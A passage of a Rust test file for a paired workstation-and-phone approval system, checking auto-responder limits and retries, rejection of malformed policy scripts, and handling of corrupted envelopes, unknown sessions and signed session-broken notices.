        for (event, decision) in events.iter().zip(&decisions) {
            assert_eq!(wks.check(event, decision), Ok(()));
        }
    }
}

#[test]
fn the_responder_stops_at_its_limits_and_retries_failures() {
    let dir = tempfile::tempdir().unwrap();
    let (mut wks, mut phone) = paired(dir.path());
    for i in 0..3 {
        wks.send(&approval(&format!("echo {i}"), RiskLevel::Low));
    }
    wks.relay.inner().fail = 2;
    let summary = auto::run(&mut phone, &Policy::ApproveAll, &options(Some(2), LONG), |_| {}).unwrap();
    assert_eq!(summary.answered, 2);
    // The third is still waiting; answered events are not answered again.
    let idle = options(None, Duration::from_millis(100));
    let summary = auto::run(&mut phone, &Policy::ApproveAll, &idle, |_| {}).unwrap();
    assert_eq!(summary.answered, 1);
    assert_eq!(wks.decisions().len(), 3);
    // A relay that stays broken does not hold the responder past its timeout.
    wks.relay.inner().fail = u32::MAX;
    let summary = auto::run(&mut phone, &Policy::ApproveAll, &idle, |_| {}).unwrap();
    assert_eq!(summary, Summary::default());
}

#[test]
fn bad_scripts_are_refused() {
    for script in [
        r#"{"action": "approve"}"#,
        r#"[{"action": "explode"}]"#,
        r#"[{"tool": "bash"}]"#,
        r#"[{"action": "steer"}]"#,
        r#"[{"action": "steer", "text": " "}]"#,
        r#"[{"action": "approve", "comand_contains": "typo"}]"#,
    ] {
        assert!(Policy::parse_script(script).is_err(), "{script} was accepted");
    }
}

#[test]
fn an_envelope_of_a_session_the_phone_does_not_hold_is_answered_with_one_notice() {
    use latch_crypto::session::{Role, Session};
    let dir = tempfile::tempdir().unwrap();
    let (mut wks, mut phone) = paired(dir.path());
    let device = wks.device_id();

    // A damaged envelope says nothing about the session: no notice.
    let good = approval("ls", RiskLevel::Low);
    let mut corrupt = wks.seal_event(&good);
    *corrupt.last_mut().unwrap() ^= 1;
    wks.relay.enqueue(&device, "evt_corrupt", corrupt);
    let items = phone.poll().unwrap().items;
    assert!(
        matches!(
            &items[..],
            [Item::Failed { error: OpenError::Crypto(CryptoError::Authentication), notice_sent: false, .. }]
        ),
        "{items:?}"
    );
    assert!(wks.relay.inner().notices.is_empty());

    // An envelope that names another session: the phone says so, signed
    // with its request key, and names that session.
    let other_id = [9u8; 16];
    let mut stranger =
        Session::from_chain_keys(Role::Workstation, common::WORKSTATION, &device, other_id, [1; 32], [2; 32]);
    let sign = |input: &[u8]| wks.identity.sign(input);
    wks.relay.enqueue(&device, "evt_foreign_1", stranger.seal_signed(b"{}", &sign).unwrap());
    let items = phone.poll().unwrap().items;
    assert!(
        matches!(
            &items[..],
            [Item::Failed { error: OpenError::Crypto(CryptoError::UnknownSession), notice_sent: true, .. }]
        ),
        "{items:?}"
    );
    let notices = wks.relay.inner().notices.clone();
    assert_eq!(notices.len(), 1);
    let (from, notice) = &notices[0];
    assert_eq!(*from, device);
    assert_eq!(notice.session_id, other_id);
    assert_eq!((notice.workstation_id.as_str(), notice.device_id.as_str()), (common::WORKSTATION, device.as_str()));
    // The workstation side of that session accepts it, with the device's
    // request key; the workstation's real session does not, because the
    // notice is about another one.
    let auth_key = wks.peer.as_ref().unwrap().device.auth_key.clone();
    assert_eq!(latch_crypto::notice::check_session_broken(notice, &stranger, &auth_key), Ok(()));
    assert!(matches!(
        latch_crypto::notice::check_session_broken(notice, &wks.peer.as_ref().unwrap().session, &auth_key),
        Err(CryptoError::Notice(_))
    ));

    // More of them, also after a restart: no second notice inside ten minutes.
    drop(phone);
    let mut phone = TestPhone::open(dir.path()).unwrap();
    for n in 2..5 {
        let sign = |input: &[u8]| wks.identity.sign(input);
        wks.relay.enqueue(&device, &format!("evt_foreign_{n}"), stranger.seal_signed(b"{}", &sign).unwrap());
    }
    let items = phone.poll().unwrap().items;
    assert_eq!(items.len(), 3);
    assert!(items.iter().all(|i| matches!(i, Item::Failed { notice_sent: false, .. })), "{items:?}");
    assert_eq!(wks.relay.inner().notices.len(), 1);

    // None of this touched the real session.
    wks.send(&good);
    assert_eq!(received(&mut phone), std::slice::from_ref(&good.event_id));
    assert_eq!(phone.broken_since(), None);
}

#[test]
fn a_verified_notice_marks_the_pairing_as_broken_and_does_nothing_else() {
    use latch_crypto::notice::sign_session_broken;
    use latch_crypto::session::Role;
    let dir = tempfile::tempdir().unwrap();
    let (mut wks, mut phone) = paired(dir.path());
    let device = wks.device_id();
    let id = phone.session_id();
    let sign = |key: &SigningIdentity, sender: Role, workstation: &str, device: &str, session: [u8; 16]| {
        sign_session_broken(key, sender, workstation, device, session, 1_800_000_000_000)
    };

    // Notices that do not count are ignored.
    let stranger = SigningIdentity::generate();
    let mut other_session = id;
    other_session[0] ^= 1;
    let ignored = [
        sign(&stranger, Role::Workstation, common::WORKSTATION, &device, id),
        sign(&wks.identity, Role::Workstation, common::WORKSTATION, &device, other_session),
        sign(&wks.identity, Role::Workstation, "wks_other", &device, id),
        sign(&wks.identity, Role::Workstation, common::WORKSTATION, "dev_other", id),
        sign(&wks.identity, Role::Phone, common::WORKSTATION, &device, id),
    ];
    for notice in ignored {
        wks.relay.set_session_broken(&device, Some(notice.clone()));
        let items = phone.poll().unwrap().items;
        assert!(matches!(&items[..], [Item::NoticeIgnored { .. }]), "{notice:?}: {items:?}");
        assert_eq!(phone.broken_since(), None);
    }

    // The real one.
    wks.relay
        .set_session_broken(&device, Some(sign(&wks.identity, Role::Workstation, common::WORKSTATION, &device, id)));
    let items = phone.poll().unwrap().items;
    assert!(matches!(&items[..], [Item::SessionBroken { sent_at_unix_ms: 1_800_000_000_000 }]), "{items:?}");
    let since = phone.broken_since().expect("the pairing is marked");
    // The mark survives a restart and is not moved by a repeated notice.
    drop(phone);
    let mut phone = TestPhone::open(dir.path()).unwrap();
    phone.poll().unwrap();
    assert_eq!(phone.broken_since(), Some(since));
    // Nothing else happened: the keys and the session are still there, and
    // the phone sent no notice of its own.
    assert!(phone.is_paired());
    let event = approval("ls", RiskLevel::Low);
    wks.send(&event);
    let items = phone.poll().unwrap().items;
    assert!(items.iter().any(|i| matches!(i, Item::Event(e) if **e == event)), "{items:?}");
    phone.decide(&event, DecisionKind::Approve, DecideOptions::default()).unwrap();
    assert_eq!(wks.decisions().len(), 1);
    assert!(wks.relay.inner().notices.is_empty());
}
